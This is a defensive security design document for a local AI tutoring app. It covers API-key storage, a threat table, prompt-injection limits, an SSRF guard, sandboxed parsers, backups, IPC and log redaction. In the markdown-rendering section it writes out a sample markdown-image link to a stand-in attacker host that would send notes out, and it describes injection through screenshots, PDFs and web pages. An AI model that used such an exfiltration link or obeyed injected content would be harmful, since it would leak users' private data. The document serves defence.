# Security and privacy
Checked 2026-12-30. **VERIFIED** = read on an official page or run on this machine. **UNVERIFIED** = secondary source, legal reading, or not run. PySide6 is not installed, so **no Qt control has been run**. No real secret was stored or read.

## Decisions
1. Keys live only in the Secret Service (KWallet's `ksecretd` owns `org.freedesktop.secrets` here, **VERIFIED**). No plaintext fallback: if unavailable, keep the key in memory for the session.
2. Text from screenshots, PDFs, OCR and the web is data. A model call that sees it gets **no tool that changes or sends anything**. Side effects need a click in native UI showing the exact values.
3. Model output is rendered with all resource loading off.
4. API calls never follow redirects. Page fetches go through the SSRF guard.
5. PDF and image parsers run in a `bwrap` sandbox with no network.
6. Unix socket for IPC, no TCP listener if avoidable.
7. No third-party executable plugins in version 1.

## Blockers for the owner (details in web-research-module.md)
- **Gemini may not be used in an app likely to be accessed by under-18s** (API terms and Google Cloud s.20(d)). **VERIFIED**. Anthropic allows minor-facing API products with safeguards (age checks, moderation, child-safety prompt, AI disclosure). OpenAI requires parental consent and age-appropriate safeguards, and no personal data of users below the digital consent age without zero data retention. **VERIFIED**. The API account holder should be an adult (parent).
- **Gemini free tier trains on inputs and humans may read them**; Google says not to send personal information. Screenshots and notes must not go there without an explicit warning. **VERIFIED**
- India's DPDP Act: verifiable parental consent for under-18s from May 2027. **UNVERIFIED** (law-firm summaries). Local-first, no telemetry and no vendor server reduce exposure.

## Threats
| # | Threat | Control |
|---|---|---|
| T1 | Key read from disk, argv, env, backup | Secret Service; stdin only; keys never in SQLite |
| T2 | Key sent elsewhere by redirect or custom base URL | No redirects; HTTPS; fixed host, custom URL needs confirmation |
| T3 | Key or private text in logs, tracebacks, core dumps | No bodies or headers logged; redaction; non-dumpable |
| T4 | Injection from screenshot, PDF, page | No tools, isolation, confirmation, validation |
| T5 | Exfiltration through images or links in model output | Resource block; link confirmation |
| T6 | Web fetch reaches localhost, LAN, metadata | SSRF guard |
| T7 | Malicious PDF or image exploits or exhausts parser | Sandbox and limits (7.5 GB RAM, no swap) |
| T8 | Another process or a web page drives the app | Socket permissions and peer check; no TCP |
| T9 | Data loss or other local users reading files | Backup API; umask 077 |
| T10 | Plugin or dependency compromise | No plugins; few, pinned, licence-checked dependencies |

**Not defended:** malware running as the same user, or root. The Secret Service does not isolate applications of one user from each other (**UNVERIFIED** for `ksecretd`).

## Keys
`secret-tool store` reads stdin when it is not a terminal and keeps any trailing newline; `lookup` adds none when piped (**VERIFIED** in libsecret source). The snippet itself was not run.
```python
import subprocess
def _attrs(p): return ["application", "newton", "provider", p]
def store_key(p, key):
    subprocess.run(["/usr/bin/secret-tool", "store", f"--label=Newton {p} API key", *_attrs(p)],
                   input=key.strip().encode(), check=True, timeout=120)      # timeout covers unlock prompt
def load_key(p):
    r = subprocess.run(["/usr/bin/secret-tool", "lookup", *_attrs(p)], capture_output=True, timeout=120)
    return r.stdout.decode() if r.returncode == 0 and r.stdout else None
def delete_key(p):
    subprocess.run(["/usr/bin/secret-tool", "clear", *_attrs(p)], timeout=120)
```
**Redirect leak (reproduced on loopback):** default `urllib` forwarded `Authorization` and `x-api-key` to the redirect target. Use this opener; a 3xx then raises `HTTPError`. Send Gemini's key in `x-goog-api-key`, never `?key=`.
```python
class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a): return None
API = urllib.request.build_opener(NoRedirect)
```

## Prompt injection
No filter is reliable (OWASP LLM01: no known fool-proof prevention, **VERIFIED**), so limit what an injected instruction can do:
- Never combine untrusted content, private data (notes, history) and an outbound channel in one step. Research planner sees only the user's topic; readers get no history.
- Screenshot: capture a region via the portal, preview it, send only on click. OCR text is untrusted. Never auto-run a search or save from it.
- Wrap untrusted text in `<untrusted id=RANDOM>` markers and say it is data. This helps; it is not a boundary.
- Check model JSON strictly (types, lengths, known keys). Strip invisible characters on the way in and out; ZWJ/ZWNJ are kept for Indic scripts.
```python
INVISIBLE = re.compile("[\u200b\u200e\u200f\u202a-\u202e\u2060-\u2064\u2066-\u2069\ufeff\U000e0000-\U000e007f]")
def clean_md(s): return INVISIBLE.sub("", s).replace("![", "!\u200b[")   # images become plain links
```

## Rendering model markdown
Qt loads remote images from rich text and `MarkdownText`, so `![](https://attacker/?q=notes)` sends data with no click. Qt says to use `PlainText` or strip tags for untrusted content. **VERIFIED** (docs). Grounded Gemini answers must not be rewritten, so the engine-level block is the real control; apply `clean_md` to other output.
```python
class SafeDoc(QTextDocument):                      # not run
    def loadResource(self, kind, url):
        return super().loadResource(kind, url) if url.scheme() == "qrc" else QByteArray()
doc.setMarkdown(text, QTextDocument.MarkdownFeature.MarkdownDialectGitHub
                      | QTextDocument.MarkdownFeature.MarkdownNoHTML)
```
- `QTextBrowser.setOpenLinks(False)`; on click allow only `https`, show the full host, then open in the system browser.
- QML: `textFormat: Text.PlainText` for untrusted strings; if Markdown is needed, also install a network-access-manager factory that refuses every request.
- Any web view (math, Google Search Suggestions): JavaScript off, separate off-the-record profile, request interceptor blocking all loads, navigations handed to the system browser. Never inject model text as HTML. **UNVERIFIED**

## SSRF guard (prototype run)
`is_global` alone is not enough: Python 3.14.10 reports NAT64 `64:ff9b::7f00:1`, multicast `224.0.0.1`, `::7f00:1` and `fec0::1` as global. **VERIFIED**
```python
BLOCK6 = [ipaddress.ip_network(n) for n in ("::/96", "64:ff9b::/96", "64:ff9b:1::/48", "fec0::/10")]
def public_ip(s):
    a = ipaddress.ip_address(s)
    if a.version == 6 and (a.ipv4_mapped or any(a in n for n in BLOCK6)): return False
    return a.is_global and not a.is_multicast

def check_url(url):                                  # repeat for every redirect hop
    u = urlsplit(url)
    if len(url) > 2048 or u.scheme != "https" or u.username or u.password or u.port not in (None, 443) or not u.hostname:
        raise ValueError("url")
    ips = [i[4][0] for i in socket.getaddrinfo(u.hostname, 443, type=socket.SOCK_STREAM)]
    if not ips or not all(map(public_ip, ips)): raise ValueError("address")
    return u, ips[0]

class Pinned(http.client.HTTPSConnection):           # connect to the checked IP: no DNS rebinding
    def __init__(self, host, ip, timeout):
        super().__init__(host, 443, timeout=timeout)
        self.ip, self.tls = ip, ssl.create_default_context()
    def connect(self):
        raw = socket.create_connection((self.ip, 443), self.timeout)
        self.sock = self.tls.wrap_socket(raw, server_hostname=self.host)
```
Also: a `threading.Timer` that shuts the socket at the total deadline; read in chunks; cap decompressed bytes with `zlib.decompressobj(31).decompress(chunk, limit)`; allow only HTML, text, JSON; no cookies; follow redirects yourself.

## Parser sandbox (run with a text file and `tesseract --version`)
```python
SANDBOX = ["/usr/bin/prlimit", "--as=1073741824", "--cpu=30", "--", "/usr/bin/bwrap", "--unshare-all",
  "--die-with-parent", "--new-session", "--clearenv", "--ro-bind", "/usr", "/usr", "--symlink", "usr/lib", "/lib",
  "--symlink", "usr/lib", "/lib64", "--symlink", "usr/bin", "/bin", "--proc", "/proc", "--dev", "/dev", "--tmpfs", "/tmp"]
# subprocess.run(SANDBOX + ["--ro-bind", path, "/in", "--", "/usr/bin/tesseract", "/in", "-"], timeout=60, ...)
```
Also cap file size and page count before parsing, and read the child's output with a size limit. If `bwrap` is missing, refuse to parse.

## Files and SQLite backup (run)
- `os.umask(0o077)` at start. Directories 0700 under XDG config, data, state; check and `chmod` existing ones. Database, `-wal`, `-shm` and backup came out 0600.
- Never copy a live database file. Use the backup API into a fresh file, check it, then rename. Restore only after `integrity_check`.
- Parameterised SQL only; `setconfig(SQLITE_DBCONFIG_DEFENSIVE, True)` and `SQLITE_DBCONFIG_TRUSTED_SCHEMA, False`; no extension loading.
- Backups hold chat history unencrypted: say so in the UI. Do not keep screenshots by default.
```python
def backup(src_path, dst_path):
    tmp = dst_path + ".part"
    os.close(os.open(tmp, os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600))
    src, dst = sqlite3.connect(src_path), sqlite3.connect(tmp)
    try:
        src.backup(dst, pages=256, sleep=0.05)
        if dst.execute("PRAGMA integrity_check").fetchone()[0] != "ok": raise RuntimeError("bad backup")
    finally:
        dst.close(); src.close()
    os.replace(tmp, dst_path)
```

## IPC socket (run)
`$XDG_RUNTIME_DIR/newton/` 0700, owned by the user, not a symlink; `flock` a lock file for single instance, then replace the stale socket; socket 0600. Commands are a fixed set without arguments (`show`, `capture`); `capture` only opens the capture UI.
```python
def handle(conn, dispatch):
    with conn:
        conn.settimeout(2)
        cred = conn.getsockopt(socket.SOL_SOCKET, socket.SO_PEERCRED, struct.calcsize("3i"))
        if struct.unpack("3i", cred)[1] != os.getuid(): return
        try:
            line = conn.makefile("rb").readline(257)
            cmd = json.loads(line)["cmd"] if len(line) <= 256 else None
        except (OSError, ValueError, KeyError, TypeError, RecursionError): return
        if isinstance(cmd, str) and cmd in COMMANDS: dispatch(cmd); conn.sendall(b"ok\n")
```
If the UI needs the stdlib HTTP server over TCP: bind 127.0.0.1, require a random per-launch bearer token (`hmac.compare_digest`), exact `Host`, reject any `Origin`, no CORS, cap bodies. Python says `http.server` is not for production and `send_header` does not reject CRLF. **VERIFIED**

## Logs and crashes (redaction and prctl run)
- Log event names, sizes, status codes, durations. Never prompts, answers, headers, request bodies, query strings or screenshot paths. Rotate; keep 0600.
- Redaction is a safety net only; key shapes are **UNVERIFIED** and change. Apply it in the formatter so tracebacks are covered.
```python
PAT = re.compile(r"(sk-[\w-]{8,}|tvly-[\w-]{8,}|AIza[\w-]{20,}|(?i:bearer)\s+[\w.-]{8,}|"
                 r"(?i:(?:api[_-]?key|x-subscription-token|x-goog-api-key|key)[\"']?\s*[:=]\s*[\"']?)[^\s\"'&,}]{8,})")
class Redact(logging.Formatter):
    def format(self, record): return PAT.sub("[REDACTED]", super().format(record))
```
- This machine sends core dumps to `systemd-coredump` (**VERIFIED**). At start call `ctypes.CDLL(None).prctl(4, 0, 0, 0, 0)` (`PR_SET_DUMPABLE`), which stops core dumps of the process.

## Plugins and dependencies
- A Python plugin in-process gets the keys and all data; it cannot be sandboxed there. Version 1: content packs are data only (JSON/Markdown, schema-checked, no paths, no code). Later plugins: separate `bwrap` process, no network, narrow IPC.
- Keep dependencies few; use distro packages or pinned hashes; never download code at run time.
- Licences for redistribution: **PyMuPDF is AGPL or commercial**: avoid unless bought. Options: Qt PDF (commercial, LGPLv3 or GPLv2; bundles PDFium) or `pypdf` (BSD-3-Clause). **VERIFIED**. PySide6 LGPL duties need review (**UNVERIFIED**).

## Still open
Run the Qt controls once PySide6 is installed (test: a markdown image pointing at a local listener must produce no request). Legal review of provider terms, minors and DPDP.

## Sources
- https://ai.google.dev/gemini-api/docs/terms , https://cloud.google.com/terms/service-terms
- https://support.claude.com/en/articles/9307344-responsible-use-of-anthropic-s-models-guidelines-for-organizations-serving-minors
- https://developers.openai.com/api/docs/guides/safety-checks/under-18-api-guidance , https://openai.com/policies/services-agreement/
- https://genai.owasp.org/llmrisk/llm01-prompt-injection/ , https://arxiv.org/abs/2506.08837
- https://doc.qt.io/qt-6/qml-qtquick-text.html , https://doc.qt.io/qt-6/qtextdocument.html , https://doc.qt.io/qt-6/qtpdf-licensing.html
- https://docs.python.org/3.14/library/http.server.html , https://docs.python.org/3.14/library/sqlite3.html
- https://raw.githubusercontent.com/GNOME/libsecret/master/tool/secret-tool.c
- https://pymupdf.readthedocs.io/en/latest/about.html , https://pypi.org/project/pypdf/
- DPDP (secondary): https://www.india-briefing.com/news/dpdp-removal-of-difficulties-order-2026-consent-data-audit-47274.html/
